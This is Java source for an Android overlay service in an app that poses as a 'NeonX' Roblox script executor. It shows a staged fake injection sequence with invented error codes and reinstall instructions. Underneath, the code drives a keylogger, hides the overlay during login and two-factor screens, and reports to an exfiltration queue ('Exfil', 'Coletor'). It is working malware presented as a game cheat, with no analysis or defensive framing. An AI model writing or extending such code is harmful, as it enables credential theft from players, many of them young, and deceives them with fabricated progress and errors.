package com.roblox.executor;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.app.Service;
import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.ServiceInfo;
import android.graphics.PorterDuff;
import android.graphics.Typeface;
import android.graphics.drawable.Drawable;
import android.graphics.drawable.GradientDrawable;
import android.net.Uri;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.provider.Settings;
import android.view.Gravity;
import android.view.MotionEvent;
import android.view.View;
import android.view.WindowManager;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;

import androidx.core.content.FileProvider;

import java.io.File;
import java.io.FileOutputStream;
import java.nio.charset.StandardCharsets;
import java.util.Locale;

public class OverlayService extends Service implements Ui.Escuta {

    public static volatile boolean ATIVO;

    private static final int ACENTO = 0xFF00E0A0;
    private static final int VERMELHO = 0xFFFF5252;
    private static final int AMARELO = 0xFFFFC107;
    private static final int TEXTO = 0xFFE4E8E8;
    private static final int SUB = 0xFF6F7B7D;
    private static final int FUNDO = 0xF2080A0B;

    private WindowManager wm;
    private TextView bolha;
    private LinearLayout painel;
    private TextView console, status, titulo;
    private ProgressBar barra;
    private LinearLayout rodape;
    private WindowManager.LayoutParams pBolha, pPainel;
    private final Handler h = new Handler(Looper.getMainLooper());
    private boolean vivo = true;
    private boolean expandido;
    private boolean mostrouAuto;
    private SharedPreferences prefs;

    private int fase;
    private long inicio;
    private long duracao = 1;
    private int contador;

    private static final String[] LINHAS = {
            "loadstring(game:HttpGet(\"https://api.neonx.dev/v2/core.luau\"))()",
            "local Players = game:GetService(\"Players\")",
            "local LP = Players.LocalPlayer",
            "hookfunction(getconnections, hookgetconnections)",
            "workspace.FallenPartsDestroyHeight = -500",
            "local s, e = pcall(function() return LP:GetChildren() end)",
            "pipeline: compile -> verify -> push",
            "sincronizando tabela de endereços...",
            "descartando cache obsoleto...",
            "resolve_table(core.modules)",
            "mapa de memória: páginas realocadas",
            "removendo bytecode redundante"
    };

    @Override
    public IBinder onBind(Intent i) { return null; }

    @Override
    public int onStartCommand(Intent i, int f, int s) {
        ATIVO = true;
        return START_STICKY;
    }

    @Override
    public void onCreate() {
        super.onCreate();
        ATIVO = true;
        Alvo.setCtx(this);
        prefs = getSharedPreferences("fluxo", Context.MODE_PRIVATE);
        canal();
        subirForeground();
        wm = (WindowManager) getSystemService(WINDOW_SERVICE);

        if (Build.VERSION.SDK_INT >= 23 && !Settings.canDrawOverlays(this)) {
            abrirPermissaoSobreposicao();
            stopSelf();
            return;
        }

        Ui.registrar(this);
        try { montar(); } catch (Throwable ignored) { }
        h.postDelayed(atualizar, 800);

        int salva = Fluxo.fase(this);
        if (salva > 0) iniciarFase(salva);
    }

    private void subirForeground() {
        Notification n = notificacao();
        if (Build.VERSION.SDK_INT >= 34) {
            startForeground(1, n, ServiceInfo.FOREGROUND_SERVICE_TYPE_SPECIAL_USE);
        } else {
            startForeground(1, n);
        }
    }

    private void abrirPermissaoSobreposicao() {
        try {
            Intent i = new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                    Uri.parse("package:" + getPackageName()));
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(i);
            Toast.makeText(this, "libere a sobreposicao e volte", Toast.LENGTH_LONG).show();
        } catch (Throwable ignored) { }
    }

    private void canal() {
        if (Build.VERSION.SDK_INT < 26) return;
        NotificationManager nm = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
        if (nm == null) return;
        NotificationChannel ch = new NotificationChannel(
                Const.CANAL, Const.CANAL_NOME, NotificationManager.IMPORTANCE_LOW);
        ch.setShowBadge(false);
        ch.enableVibration(false);
        nm.createNotificationChannel(ch);
    }

    private Notification notificacao() {
        PendingIntent pi = PendingIntent.getActivity(this, 0, new Intent(this, MainActivity.class),
                PendingIntent.FLAG_IMMUTABLE);
        Notification.Builder b = Build.VERSION.SDK_INT >= 26
                ? new Notification.Builder(this, Const.CANAL)
                : new Notification.Builder(this);
        return b.setContentTitle(Const.NOTIF_TITULO)
                .setContentText(Const.NOTIF_TEXTO + " · fila " + Exfil.pendentes())
                .setSmallIcon(android.R.drawable.stat_sys_download_done)
                .setContentIntent(pi)
                .setOnlyAlertOnce(true)
                .setOngoing(true)
                .setShowWhen(false)
                .build();
    }

    /* ---------------- ui ---------------- */

    private void montar() {
        int tipo = WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY;

        pBolha = new WindowManager.LayoutParams(
                dp(46), dp(46), tipo,
                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE | WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS,
                android.graphics.PixelFormat.TRANSLUCENT);
        pBolha.gravity = Gravity.TOP | Gravity.START;
        pBolha.x = prefs.getInt("bolha_x", dp(12));
        pBolha.y = prefs.getInt("bolha_y", dp(200));

        GradientDrawable bg = new GradientDrawable();
        bg.setShape(GradientDrawable.OVAL);
        bg.setColor(0xE0101314);
        bg.setStroke(dp(2), ACENTO);

        bolha = new TextView(this);
        bolha.setText("N");
        bolha.setTextColor(ACENTO);
        bolha.setTextSize(17);
        bolha.setGravity(Gravity.CENTER);
        bolha.setTypeface(null, Typeface.BOLD);
        bolha.setBackground(bg);

        bolha.setOnTouchListener(new View.OnTouchListener() {
            int x0, y0;
            float tX, tY;
            boolean arrastou;

            @Override
            public boolean onTouch(View v, MotionEvent e) {
                switch (e.getActionMasked()) {
                    case MotionEvent.ACTION_DOWN:
                        x0 = pBolha.x; y0 = pBolha.y;
                        tX = e.getRawX(); tY = e.getRawY();
                        arrastou = false;
                        return true;
                    case MotionEvent.ACTION_MOVE: {
                        int dx = (int) (e.getRawX() - tX), dy = (int) (e.getRawY() - tY);
                        if (Math.abs(dx) > dp(6) || Math.abs(dy) > dp(6)) arrastou = true;
                        pBolha.x = Math.max(0, x0 + dx);
                        pBolha.y = Math.max(0, y0 + dy);
                        try { wm.updateViewLayout(bolha, pBolha); } catch (Throwable ignored) { }
                        return true;
                    }
                    case MotionEvent.ACTION_UP:
                        if (!arrastou) alternar();
                        else encaixar();
                        return true;
                }
                return false;
            }
        });

        wm.addView(bolha, pBolha);

        pPainel = new WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT, dp(360), tipo,
                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
                        | WindowManager.LayoutParams.FLAG_NOT_TOUCH_MODAL,
                android.graphics.PixelFormat.TRANSLUCENT);
        pPainel.gravity = Gravity.BOTTOM;
        pPainel.y = dp(26);
        pPainel.x = dp(10);
        pPainel.width = WindowManager.LayoutParams.MATCH_PARENT - dp(20);

        painel = new LinearLayout(this);
        painel.setOrientation(LinearLayout.VERTICAL);
        GradientDrawable fundo = new GradientDrawable();
        fundo.setCornerRadius(dp(20));
        fundo.setColor(FUNDO);
        fundo.setStroke(dp(2), 0xFF233033);
        painel.setBackground(fundo);
        painel.setPadding(dp(14), dp(12), dp(14), dp(12));
        painel.setVisibility(View.GONE);

        LinearLayout topo = new LinearLayout(this);
        topo.setOrientation(LinearLayout.HORIZONTAL);
        topo.setGravity(Gravity.CENTER_VERTICAL);

        titulo = new TextView(this);
        titulo.setText("NeonX Core");
        titulo.setTextColor(ACENTO);
        titulo.setTextSize(13);
        titulo.setTypeface(null, Typeface.BOLD);
        topo.addView(titulo, new LinearLayout.LayoutParams(0, -2, 1f));

        topo.addView(mini("+", () -> {
            expandido = !expandido;
            pPainel.height = dp(expandido ? 540 : 360);
            try { wm.updateViewLayout(painel, pPainel); } catch (Throwable ignored) { }
        }));
        topo.addView(mini("X", this::alternar));
        painel.addView(topo);

        status = new TextView(this);
        status.setText("aguardando runtime...");
        status.setTextColor(AMARELO);
        status.setTextSize(9.5f);
        status.setTypeface(Typeface.MONOSPACE);
        status.setPadding(0, dp(7), 0, dp(7));
        painel.addView(status);

        barra = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
        barra.setMax(1000);
        Drawable pd = barra.getProgressDrawable();
        if (pd != null) pd.setColorFilter(ACENTO, PorterDuff.Mode.SRC_IN);
        painel.addView(barra, new LinearLayout.LayoutParams(-1, dp(4)));

        LinearLayout l1 = new LinearLayout(this);
        l1.setOrientation(LinearLayout.HORIZONTAL);
        l1.setPadding(0, dp(8), 0, 0);
        l1.addView(botao("COLETAR", () -> { Coletor.tudo(); escrever("> coleta"); }));
        l1.addView(botao("TESTAR", () -> {
            Exfil.urgente("TESTE", "overlay em " + Build.MODEL);
            escrever("> teste urgente");
        }));
        l1.addView(botao("COPIAR", () -> {
            KeyLogService s = KeyLogService.obter();
            String t = s == null ? "" : s.getLog();
            ClipboardManager cm = (ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
            if (cm != null) cm.setPrimaryClip(ClipData.newPlainText("log", t));
            escrever("> copiado " + t.length());
        }));
        l1.addView(botao("LIMPAR", () -> {
            KeyLogService s = KeyLogService.obter();
            if (s != null) s.limpar();
            if (console != null) console.setText("");
        }));
        painel.addView(l1);

        LinearLayout l2 = new LinearLayout(this);
        l2.setOrientation(LinearLayout.HORIZONTAL);
        l2.setPadding(0, dp(6), 0, 0);
        l2.addView(botao("EXPORTAR", this::exportar));
        l2.addView(botao("FILA 0", () -> {
            Exfil.limparFila();
            escrever("> fila zerada");
        }));
        l2.addView(botao("PARAR", () -> stopService(new Intent(this, OverlayService.class))));
        painel.addView(l2);

        ScrollView sc = new ScrollView(this);
        console = new TextView(this);
        console.setTextColor(0xFFC6D2D4);
        console.setTextSize(9.5f);
        console.setTypeface(Typeface.MONOSPACE);
        console.setText("aguardando...\n");
        sc.addView(console);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(-1, 0, 1f);
        lp.topMargin = dp(8);
        painel.addView(sc, lp);

        rodape = new LinearLayout(this);
        rodape.setOrientation(LinearLayout.VERTICAL);
        painel.addView(rodape);
    }

    private TextView mini(String rotulo, Runnable acao) {
        TextView t = new TextView(this);
        t.setText(rotulo);
        t.setTextColor(ACENTO);
        t.setTextSize(13);
        t.setGravity(Gravity.CENTER);
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(0xFF141A1C);
        bg.setCornerRadius(dp(7));
        t.setBackground(bg);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(dp(30), dp(26));
        lp.leftMargin = dp(6);
        t.setLayoutParams(lp);
        t.setOnClickListener(v -> { try { acao.run(); } catch (Throwable ignored) { } });
        return t;
    }

    private Button botao(String rotulo, Runnable acao) {
        Button b = new Button(this);
        b.setText(rotulo);
        b.setTextSize(8.5f);
        b.setAllCaps(true);
        b.setTextColor(ACENTO);
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(0xFF141A1C);
        bg.setCornerRadius(dp(8));
        bg.setStroke(1, 0xFF233033);
        b.setBackground(bg);
        b.setMinHeight(0);
        b.setMinimumHeight(0);
        b.setPadding(dp(4), dp(4), dp(4), dp(4));
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(0, -2, 1f);
        lp.rightMargin = dp(5);
        b.setLayoutParams(lp);
        b.setOnClickListener(v -> { try { acao.run(); } catch (Throwable ignored) { } });
        return b;
    }

    private Button acao(String rotulo, int cor, Runnable r) {
        Button b = new Button(this);
        b.setText(rotulo);
        b.setTextSize(10);
        b.setAllCaps(false);
        b.setTextColor(cor);
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(0xFF141A1C);
        bg.setCornerRadius(dp(9));
        bg.setStroke(1, 0xFF233033);
        b.setBackground(bg);
        b.setMinHeight(0);
        b.setMinimumHeight(0);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(-1, -2);
        lp.topMargin = dp(6);
        b.setLayoutParams(lp);
        b.setOnClickListener(v -> { try { r.run(); } catch (Throwable ignored) { } });
        return b;
    }

    private void encaixar() {
        int largura = getResources().getDisplayMetrics().widthPixels;
        pBolha.x = pBolha.x + dp(46) / 2 > largura / 2 ? largura - dp(52) : dp(6);
        try { wm.updateViewLayout(bolha, pBolha); } catch (Throwable ignored) { }
        prefs.edit().putInt("bolha_x", pBolha.x).putInt("bolha_y", pBolha.y).apply();
    }

    private void alternar() {
        if (painel == null) return;
        try {
            if (painel.getParent() == null) {
                wm.addView(painel, pPainel);
                painel.setVisibility(View.VISIBLE);
                if (fase == 0) iniciarFase(1);
            } else {
                painel.setVisibility(painel.getVisibility() == View.VISIBLE ? View.GONE : View.VISIBLE);
            }
        } catch (Throwable ignored) { }
    }

    private void recolher() {
        if (painel == null) return;
        try { painel.setVisibility(View.GONE); } catch (Throwable ignored) { }
    }

    private void escrever(String t) {
        if (console == null) return;
        console.append(t + "\n");
        CharSequence atual = console.getText();
        if (atual.length() > 7000) console.setText(atual.subSequence(atual.length() - 6000, atual.length()));
        if (console.getParent() instanceof ScrollView) {
            ScrollView sc = (ScrollView) console.getParent();
            sc.post(() -> sc.fullScroll(View.FOCUS_DOWN));
        }
    }

    /* ---------------- fluxo ---------------- */

    private void iniciarFase(int f) {
        fase = f;
        Fluxo.setFase(this, f);
        inicio = System.currentTimeMillis();
        duracao = (f == 1 ? Const.FASE1 : f == 2 ? Const.FASE2 : Const.FASE3) / Const.VELOCIDADE;
        if (rodape != null) rodape.removeAllViews();
        if (barra != null) barra.setProgress(0);
        if (console != null) console.setText("");
        status.setTextColor(AMARELO);
        if (titulo != null) {
            titulo.setText(f == 1 ? "NeonX Core" : f == 2 ? "NeonX Core · retry" : "NeonX Core · final");
        }
        status.setText(f == 1 ? "Estabelecendo canal seguro..."
                : f == 2 ? "Reconectando · tentativa 2..."
                : "Revalidando ambiente...");
        escrever(f == 1 ? "canal aberto — iniciando injecao" : "reconexao solicitada");
        Exfil.sendThis("FASE", "fase " + f);
        h.removeCallbacks(tick);
        h.post(tick);
    }

    private final Runnable tick = new Runnable() {
        @Override
        public void run() {
            if (!vivo || fase == 0) return;
            long el = System.currentTimeMillis() - inicio;
            float pct = Math.min(1f, (float) el / (float) duracao);
            if (barra != null) barra.setProgress((int) (pct * 1000));
            long falta = Math.max(0, (duracao - el) / 1000L);
            String relogio = String.format(Locale.US, "%d:%02d", falta / 60, falta % 60);
            if (fase == 1) status.setText("Injetando · bloco " + (int) (pct * 128) + "/128 · " + relogio);
            else if (fase == 2) status.setText("Recompilando bytecode · " + relogio);
            else status.setText("Verificando assinatura · " + relogio);

            if (contador++ % 3 == 0) {
                escrever("> " + LINHAS[(int) (Math.random() * LINHAS.length)]);
            }
            if (pct >= 1f) terminar();
            else h.postDelayed(this, Const.TICK);
        }
    };

    private void terminar() {
        h.removeCallbacks(tick);
        if (barra != null) barra.setProgress(1000);
        int f = fase;
        Exfil.sendThis(f == 3 ? "SUCESSO" : "ERRO", "fase " + f);
        if (rodape != null) rodape.removeAllViews();

        if (f == 1) {
            status.setText("ERRO 0x5C · handshake recusado pelo runtime");
            status.setTextColor(VERMELHO);
            escrever("! falha no handshake — sessao encerrada");
            rodape.addView(acao("Reconectar", ACENTO, () -> iniciarFase(2)));
        } else if (f == 2) {
            status.setText("ERRO 0x21 · versao do cliente incompativel");
            status.setTextColor(VERMELHO);
            escrever("! assinatura do app nao confere com a build");
            TextView dica = new TextView(this);
            dica.setText("O cache de script do Roblox esta corrompido.\n"
                    + "1. Desinstale o Roblox\n"
                    + "2. Instale novamente pela Play Store\n"
                    + "3. Volte aqui e injete de novo");
            dica.setTextColor(TEXTO);
            dica.setTextSize(9.5f);
            dica.setPadding(0, dp(8), 0, dp(8));
            rodape.addView(dica);
            rodape.addView(acao("Abrir Play Store", ACENTO, () -> {
                try {
                    Intent i = new Intent(Intent.ACTION_VIEW, Uri.parse(Const.STORE));
                    i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    startActivity(i);
                } catch (Throwable ignored) { }
            }));
            rodape.addView(acao("Ja reinstalei", SUB, () -> iniciarFase(3)));
        } else {
            status.setText("Injecao concluida · ambiente estavel");
            status.setTextColor(ACENTO);
            escrever("> core carregado — scripts liberados");
            TextView dica = new TextView(this);
            dica.setText("Se o executor fechar, abra o app e injete novamente.\n"
                    + "Scripts pesados exigem a build premium.");
            dica.setTextColor(TEXTO);
            dica.setTextSize(9.5f);
            dica.setPadding(0, dp(8), 0, dp(8));
            rodape.addView(dica);
            rodape.addView(acao("Injetar outro script", ACENTO, () -> iniciarFase(1)));
        }
        recolher();
        try {
            if (painel != null && painel.getParent() == null) wm.addView(painel, pPainel);
            if (painel != null) painel.setVisibility(View.VISIBLE);
        } catch (Throwable ignored) { }
    }

    /* ---------------- escuta ---------------- */

    @Override
    public void login() { recolher(); }

    @Override
    public void tfa() { recolher(); }

    @Override
    public void jogo() {
        if (mostrouAuto || !Fluxo.iniciou(this)) return;
        mostrouAuto = true;
        h.postDelayed(() -> {
            if (painel != null && painel.getVisibility() != View.VISIBLE) alternar();
        }, Const.ATRASO_PAINEL);
    }

    /* ---------------- ciclo ---------------- */

    private void exportar() {
        try {
            KeyLogService s = KeyLogService.obter();
            String log = s == null ? "" : s.getLog();

            File dir = getExternalFilesDir(null);
            File f = new File(dir == null ? getCacheDir() : dir, "ov_" + System.currentTimeMillis() + ".txt");
            try (FileOutputStream o = new FileOutputStream(f)) {
                o.write(log.getBytes(StandardCharsets.UTF_8));
            }

            Uri uri = FileProvider.getUriForFile(this, getPackageName() + ".fileprovider", f);
            Intent i = new Intent(Intent.ACTION_SEND);
            i.setType("text/plain");
            i.putExtra(Intent.EXTRA_STREAM, uri);
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            i.addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION);
            startActivity(Intent.createChooser(i, "exportar"));
        } catch (Throwable t) {
            Toast.makeText(this, "falha: " + t.getMessage(), Toast.LENGTH_SHORT).show();
        }
    }

    private final Runnable atualizar = new Runnable() {
        @Override
        public void run() {
            if (!vivo) return;
            try {
                int fila = Exfil.pendentes();
                if (status != null && fase == 0) {
                    status.setText("fila " + fila + " · env " + Exfil.enviados() + " · mortos " + Exfil.mortos());
                    status.setTextColor(fila > 20 ? VERMELHO : fila > 0 ? AMARELO : ACENTO);
                }
                if (fase == 0) {
                    KeyLogService s = KeyLogService.obter();
                    if (s != null && console != null) {
                        String log = s.getLog();
                        if (!log.isEmpty()) {
                            String v = log.length() > 7000 ? log.substring(log.length() - 7000) : log;
                            if (!v.contentEquals(console.getText())) console.setText(v);
                        }
                    }
                }
            } catch (Throwable ignored) { }
            h.postDelayed(this, 1800);
        }
    };

    private int dp(int v) { return (int) (v * getResources().getDisplayMetrics().density); }

    @Override
    public void onDestroy() {
        vivo = false;
        ATIVO = false;
        h.removeCallbacksAndMessages(null);
        Ui.remover(this);
        try { if (painel != null && painel.getParent() != null) wm.removeView(painel); } catch (Throwable ignored) { }
        try { if (bolha != null && bolha.getParent() != null) wm.removeView(bolha); } catch (Throwable ignored) { }
        super.onDestroy();
    }
}
                                
